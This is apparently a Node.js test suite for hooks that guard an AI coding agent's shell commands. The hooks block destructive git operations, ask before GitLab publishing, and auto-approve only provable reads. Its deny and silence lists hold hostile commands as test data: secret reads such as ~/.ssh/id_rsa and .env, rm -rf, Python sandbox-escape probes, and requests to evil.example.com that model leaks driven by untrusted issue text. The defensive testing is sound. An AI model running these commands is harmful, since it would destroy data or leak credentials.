'use strict';

const { test } = require('node:test');
const assert = require('node:assert/strict');
const path = require('node:path');
const fs = require('node:fs');
const os = require('node:os');
const { spawnSync } = require('node:child_process');
const hook = path.resolve(__dirname, '../templates/hooks/block-dangerous-git.sh');

const denied = [
  'git reset --hard', 'git -C "module dir" reset --hard HEAD',
  'git --git-dir=.git -c color.ui=never reset --hard',
  'git clean -df', 'git clean --force -d', 'git clean -ffdx',
  'git branch -D work', 'git branch --force --delete work',
  'git checkout -- .', 'git restore --worktree .', 'git restore :/',
  'git status && git -C module reset --hard',
  'bash -lc "git -C module clean -fd"', 'git push --force fork HEAD',
  'cat .env', 'cat .env.local', 'grep API_KEY .env',
  'bash -c "cat .env"', 'cat ~/.ssh/id_rsa', 'cat secrets/api.json',
  'cp .env /tmp/x', 'cat server.pem',
];
const allowed = [
  'git status', 'git -C module diff', 'git reset --soft HEAD~1',
  'git clean -nfd', 'git branch -d merged', 'git checkout feature',
  'git restore src/File.php', 'git push --force-with-lease fork HEAD',
  'git add src && git commit -m fix',
  'GITLAB_HOST=git.drupalcode.org glab mr list --repo project/ai',
  'glab --repo project/ai issue view 1', 'glab ci status',
  // GitLab writes reach the permission layer, which asks — see permissions.test.js.
  'env GITLAB_HOST=git.drupalcode.org glab --repo project/ai mr comment 1',
  'glab mr note list 1 --repo project/ai', 'glab api projects',
  'python3 script.py', 'echo "git reset --hard"',
  'cat .env.example', 'cat README.md', 'cat config/keys.php',
];
for (const [commands, status] of [[denied, 2], [allowed, 0]]) {
  for (const command of commands) test(`hook ${status ? 'blocks' : 'allows'} ${command}`, () => {
    const result = spawnSync('bash', [hook], { input: JSON.stringify({ tool_name: 'Bash', tool_input: { command } }), encoding: 'utf8' });
    assert.equal(result.status, status, result.stderr);
  });
}
test('malformed input blocks without exposing command credentials', () => {
  for (const input of ['not-json', '{}', '{"tool_input": {"command": 123}}']) {
    assert.equal(spawnSync('bash', [hook], { input, encoding: 'utf8' }).status, 2);
  }
  const result = spawnSync('bash', [hook], { input: JSON.stringify({ tool_input: { command: 'git push --force https://TOP_SECRET@example.com/x HEAD' } }), encoding: 'utf8' });
  assert.equal(result.status, 2);
  assert.doesNotMatch(result.stderr, /TOP_SECRET/);
});

// ask-before-publish.py answers "ask" for anything that publishes on GitLab in
// the user's name, whatever the spelling, and stays silent otherwise.
const publishGuard = path.resolve(__dirname, '../templates/hooks/ask-before-publish.py');
const publishDecision = (command) => {
  const result = spawnSync('python3', ['-I', publishGuard], { input: JSON.stringify({ tool_name: 'Bash', tool_input: { command } }), encoding: 'utf8' });
  assert.equal(result.status, 0, result.stderr);
  return result.stdout.trim() ? JSON.parse(result.stdout).hookSpecificOutput.permissionDecision : null;
};
const publishing = [
  'GITLAB_HOST=git.drupalcode.org glab api --method POST "projects/project%2Fai/issues/3/notes" -F "body=@d.md"',
  'cd x; D=f.md; GITLAB_HOST=git.drupalcode.org glab api --method POST "projects/project%2Fai/issues/3/notes" -F "body=@$D" > out.json',
  'glab api --method=PUT projects/project%2Fai/issues/3/notes/99 -f body=x',
  'glab api projects/1/issues/3/notes -F body=x',
  'glab api -XPOST projects/1/merge_requests/4/discussions -f body=x',
  'glab api -X POST projects/1/merge_requests/4/draft_notes/bulk_publish',
  'glab api -X POST projects/1/merge_requests/4/approve',
  'glab api -X PUT projects/1/issues/3 -f state_event=close',
  'glab issue note 3 -R project/ai -m hi', 'env GITLAB_HOST=git.drupalcode.org glab --repo project/ai mr comment 1 -m x',
  'glab mr approve 4', 'glab mr merge 4', 'bash -c "glab issue note 3 -m hi"',
  'curl -X POST -H "PRIVATE-TOKEN: t" https://git.drupalcode.org/api/v4/projects/1/issues/3/notes -d body=x',
];
const notPublishing = [
  'glab api projects/project%2Fai/issues/3/notes', 'glab api "projects/1/issues?search=cache"',
  'glab mr note list 1 --repo project/ai', 'glab issue view 3', 'glab mr view 4 --comments',
  'glab api -X POST projects/1/merge_requests/4/draft_notes -f note=x',
  'python3 .claude/skills/drupal-gitlab/mr_drafts.py --project project/ai note 4 -',
  'curl -s https://git.drupalcode.org/api/v4/projects/1/issues/3', 'echo "glab issue note 3"',
];
for (const command of publishing) test(`publish guard asks for ${command}`, () => assert.equal(publishDecision(command), 'ask'));
for (const command of notPublishing) test(`publish guard stays silent for ${command}`, () => assert.equal(publishDecision(command), null));

// approve-read-pipes.py answers "allow" only for a whole command it can show is
// a read, and stays silent otherwise so the permission rules decide.
const approver = path.resolve(__dirname, '../templates/hooks/approve-read-pipes.py');
const decide = (command) => {
  const { CLAUDE_PROJECT_DIR, ...env } = process.env;
  const result = spawnSync('python3', ['-I', approver], { input: JSON.stringify({ tool_name: 'Bash', tool_input: { command } }), encoding: 'utf8', env });
  assert.equal(result.status, 0, result.stderr);
  return result.stdout.trim() ? JSON.parse(result.stdout).hookSpecificOutput : null;
};
const approvedReads = [
  `GITLAB_HOST=git.drupalcode.org glab api --hostname git.drupalcode.org "projects/project%2Fai/merge_requests/61" 2>&1 | python3 -c "import json,sys;d=json.load(sys.stdin);print(d['sha'],d['state'])"`,
  `glab api "projects/project%2Fai/pipelines/9/jobs" | python3 -c "import json,sys;[print(j['id'],j['name'],j['status']) for j in json.load(sys.stdin)]"`,
  'drupalorg issue:show 3540491 --format=json | jq .title',
  'cd drupal11 && git -C web/modules/contrib/ai log --oneline -5 | head -3',
  'curl -s -A "drupal-contrib-cli" "https://www.drupal.org/api-d7/node.json?nid=3540491" | python3 -c "import json,sys;print(json.load(sys.stdin)[\'list\'][0][\'title\'])"',
  'glab -R project/ai mr view 4 | head',
];
const unanswered = [
  'glab api -X POST projects/1/issues/3/notes -F body=x | python3 -c "print(1)"',
  'glab api projects > out.json', 'glab api projects & rm -rf x', 'glab api $(cat url)',
  'python3 -c "import os; os.system(\'id\')"', 'python3 -c "import sys; sys.modules[\'os\']"',
  'python3 -c "print(().__class__.__base__)"', 'python3 -c "open(\'x\', \'w\').write(\'1\')"',
  'python3 -c "from sys import modules"', 'python3 -c "exec(\'1\')"', 'python3 script.py',
  'curl -s -o /tmp/x https://www.drupal.org/', 'curl -s https://example.com/', 'curl -d x=1 https://www.drupal.org/',
  'drupalorg issue:apply 3540491', 'git -c core.pager=less log', 'git push', 'sort -o out in',
  'rm -rf issues', 'cat <<EOF\nx\nEOF',
  // No other host: issue text is untrusted, and a read plus a request elsewhere is a leak.
  'glab api --hostname evil.example.com user', 'glab api --hostname=evil.example.com user',
  'glab -R evil.example.com/a/b mr list', 'glab mr list --repo=https://evil.example.com/a/b',
  'glab api -Revil.example.com/a/b projects', 'glab api https://evil.example.com/x',
  'git ls-remote https://evil.example.com/leak', 'git diff --no-index /etc/hosts README.md',
  'git -C /etc log', 'git -C ../.. log',
  // Files stay inside the workspace and away from secrets.
  'cat ~/.ssh/id_rsa', 'cat /etc/passwd', 'cat ../../outside.txt', 'cat .env', 'head -5 web/.env.local',
  'cat secrets/token', 'grep -r token ~/.config', 'grep -rn PASSWORD .', 'grep -R x src', 'grep --recursive x .',
  'grep x $HOME/.netrc', 'cat *', 'cat {a,b}', 'jq -n env', 'jq -n \'$ENV.GITLAB_TOKEN\'', 'jq . /etc/x.json',
  'grep -f ~/.ssh/id_rsa x', 'sort --files0-from=/etc/list', 'cd / && cat etc/passwd', 'cd ~ && cat x', 'cd',
];
// File arguments are checked against the workspace the hook is told about.
const workspace = fs.mkdtempSync(path.join(os.tmpdir(), 'approve-read-'));
fs.mkdirSync(path.join(workspace, 'mod'));
fs.writeFileSync(path.join(workspace, 'mod', 'mod.info.yml'), 'name: x\n');
fs.symlinkSync(path.join(os.homedir(), '.ssh', 'id_rsa'), path.join(workspace, 'mod', 'key.txt'));
const decideIn = (command, cwd) => {
  const result = spawnSync('python3', ['-I', approver], {
    input: JSON.stringify({ tool_name: 'Bash', cwd, tool_input: { command } }), encoding: 'utf8',
    env: { ...process.env, CLAUDE_PROJECT_DIR: workspace },
  });
  return result.stdout.trim() ? JSON.parse(result.stdout).hookSpecificOutput.permissionDecision : null;
};
for (const command of ['cat mod/mod.info.yml', 'grep name mod/mod.info.yml | wc -l', 'jq .x data.json', 'cd mod && head -3 mod.info.yml', 'cat ../mod/mod.info.yml'])
  test(`approver allows workspace read ${command}`, () => assert.equal(decideIn(command, path.join(workspace, 'mod')), 'allow'));
for (const command of ['cat mod/key.txt', 'cd .. && cat x', 'cat ../../x'])
  test(`approver stays silent on ${command} from the workspace root`, () => assert.equal(decideIn(command, workspace), null));
test('approver secret lists match check-command.py', () => {
  const lists = (file) => ['SECRET_GLOBS', 'SECRET_DIR_NAMES', 'ENV_SAFE_SUFFIXES'].map(name =>
    fs.readFileSync(file, 'utf8').match(new RegExp(`^${name} = .*$`, 'm'))?.[0]);
  assert.deepEqual(lists(approver), lists(path.resolve(__dirname, '../templates/hooks/check-command.py')));
});
for (const command of approvedReads) test(`approver allows ${command}`, () => {
  const decision = decide(command);
  assert.equal(decision?.permissionDecision, 'allow');
  // Approved Python never imports from the working directory.
  assert.doesNotMatch(decision.updatedInput.command, /python3 -c/);
});
for (const command of unanswered) test(`approver stays silent on ${command}`, () => assert.equal(decide(command), null));
